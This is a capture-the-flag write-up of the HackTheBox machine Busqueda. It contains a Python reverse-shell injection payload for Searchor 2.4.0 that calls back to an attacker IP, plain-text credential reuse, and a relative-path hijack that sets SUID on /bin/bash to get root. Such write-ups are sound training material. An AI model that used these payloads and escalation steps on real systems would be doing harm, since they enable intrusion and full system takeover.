---
description: >-
  Busqueda HackTheBox Easy Linux machine writeup covering Searchor 2.4.0 remote
  code execution, Gitea credential reuse, Docker inspection, and relative path
  hijacking through a sudo Python script.
icon: linux
---

# Busqueda HackTheBox Writeup: Searchor RCE and Relative Path Hijacking

{% embed url="https://app.hackthebox.com/machines/Busqueda" %}

{% hint style="warning" %}
**Skills:**

* Searchor 2.4.0 command injection
* Gitea credential reuse
* Docker container inspection
* Relative path hijacking
{% endhint %}

## Reconnaissance

### Workspace setup

Check VPN connectivity and create directories for Nmap results, discovered content, scripts, and exploits.

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.228.217

mkdir {nmap,content,script,exploit}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (8) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Port discovery

Scan all TCP ports and save the open ports in `allPorts`.

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.129.228.217 -oG allPorts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### Service enumeration

Scan the discovered SSH and HTTP services for versions and default scripts.

{% code overflow="wrap" %}
```bash
nmap -sCV -p22,80 10.129.228.217 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Add the target domain to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.228.217 searcher.htb' >> /etc/hosts
```
{% endcode %}

### Web application analysis

Port 80 serves a Flask application built with Python.

<figure><img src="../../.gitbook/assets/image (3) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The application uses Searchor 2.4.0. Initial testing suggests server-side command injection.

<figure><img src="../../.gitbook/assets/image (4) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The linked project demonstrates reverse-shell execution through the Searchor 2.4.0 vulnerability.

{% embed url="https://github.com/nexis-nexis/Searchor-2.4.0-POC-Exploit-" %}

## Initial access

### Reverse shell

Start a listener on port 4444.

{% code overflow="wrap" %}
```bash
nc -nvlp 4444
```
{% endcode %}

Submit the following payload through the application's search field.

{% code overflow="wrap" %}
```bash
', exec("import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('10.10.15.2',4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(['/bin/sh','-i']);"))#
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (5) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

### TTY upgrade

Stabilize the shell.

{% code overflow="wrap" %}
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z.
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```
{% endcode %}

## Privilege escalation

### Gitea credentials and SSH access

A `.git` directory is present.

<figure><img src="../../.gitbook/assets/image (6) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The configuration file contains Gitea credentials.

* Username: `cody`
* Password: `jh1usoih2bkjaspwe92`

<figure><img src="../../.gitbook/assets/image (7) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The password is also valid for user `svc`. Connect over SSH.

{% code overflow="wrap" %}
```bash
sshpass -p "jh1usoih2bkjaspwe92" ssh "svc"@"10.129.228.217"
```
{% endcode %}

This provides access to `user.txt`.

<figure><img src="../../.gitbook/assets/image (8) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Add the Gitea hostname to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.228.217 gitea.searcher.htb' >> /etc/hosts
```
{% endcode %}

### Sudo enumeration

The `svc` user can execute a Python script as root.

{% code overflow="wrap" %}
```bash
sudo -l
```
{% endcode %}

* sudo /usr/bin/python3 /opt/scripts/system-checkup.py \*

<figure><img src="../../.gitbook/assets/image (2290).png" alt=""><figcaption></figcaption></figure>

The script supports three actions:

* `docker-ps`: List running Docker containers.
* `docker-inspect`: Inspect a specific Docker container.
* `full-checkup`: Run a full system checkup.

Use `docker-ps` to list the available containers. It reveals Gitea and `mysql_db`.

<figure><img src="../../.gitbook/assets/image (2291).png" alt=""><figcaption></figcaption></figure>

### Docker configuration inspection

Review the Docker `inspect` documentation.

{% embed url="https://docs.docker.com/reference/cli/docker/inspect/" %}

Use `docker-inspect` to read a container configuration.

{% code overflow="wrap" %}
```bash
docker-inspect --format='{{json .Config}}' dockerid
```
{% endcode %}

Inspect both container configurations.

{% code overflow="wrap" %}
```bash
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect --format='{{json .Config}}' 960873171e2e > gitea.json

sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect --format='{{json .Config}}' f84a6b33fb5a > mysql.json
```
{% endcode %}

The Gitea configuration contains a password.

{% code overflow="wrap" %}
```bash
yuiu1hoiu4i5ho1uh
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2292).png" alt=""><figcaption></figcaption></figure>

This password belongs to the Gitea administrator account.

The administrator has private scripts. One of them, `full-checkup.sh`, is called by the sudo-enabled script.

<figure><img src="../../.gitbook/assets/image (2293).png" alt=""><figcaption></figcaption></figure>

The script source is:

{% code overflow="wrap" %}
```python
#!/bin/bash
import subprocess
import sys

actions = ['full-checkup', 'docker-ps','docker-inspect']

def run_command(arg_list):
    r = subprocess.run(arg_list, capture_output=True)
    if r.stderr:
        output = r.stderr.decode()
    else:
        output = r.stdout.decode()

    return output


def process_action(action):
    if action == 'docker-inspect':
        try:
            _format = sys.argv[2]
            if len(_format) == 0:
                print(f"Format can't be empty")
                exit(1)
            container = sys.argv[3]
            arg_list = ['docker', 'inspect', '--format', _format, container]
            print(run_command(arg_list)) 
        
        except IndexError:
            print(f"Usage: {sys.argv[0]} docker-inspect <format> <container_name>")
            exit(1)
    
        except Exception as e:
            print('Something went wrong')
            exit(1)
    
    elif action == 'docker-ps':
        try:
            arg_list = ['docker', 'ps']
            print(run_command(arg_list)) 
        
        except:
            print('Something went wrong')
            exit(1)

    elif action == 'full-checkup':
        try:
            arg_list = ['./full-checkup.sh']
            print(run_command(arg_list))
            print('[+] Done!')
        except:
            print('Something went wrong')
            exit(1)
            

if __name__ == '__main__':

    try:
        action = sys.argv[1]
        if action in actions:
            process_action(action)
        else:
            raise IndexError

    except IndexError:
        print(f'Usage: {sys.argv[0]} <action> (arg1) (arg2)')
        print('')
        print('     docker-ps     : List running docker containers')
        print('     docker-inspect : Inpect a certain docker container')
        print('     full-checkup  : Run a full system checkup')
        print('')
        exit(1)
```
{% endcode %}

### Relative path hijacking

`full-checkup` executes `./full-checkup.sh` with a relative path. Create a malicious script in `/tmp`.

{% code overflow="wrap" %}
```bash
cd /tmp
cat > full-checkup.sh <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x full-checkup.sh
export PATH=/tmp:$PATH
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2294).png" alt=""><figcaption></figcaption></figure>

Run the sudo command. It returns `Done!`.

{% code overflow="wrap" %}
```bash
sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup
```
{% endcode %}

The SUID permission on Bash has changed.

Start a privileged Bash shell.

{% code overflow="wrap" %}
```bash
/bin/bash -p
```
{% endcode %}

This provides the root flag.

<figure><img src="../../.gitbook/assets/image (2296).png" alt=""><figcaption></figcaption></figure>
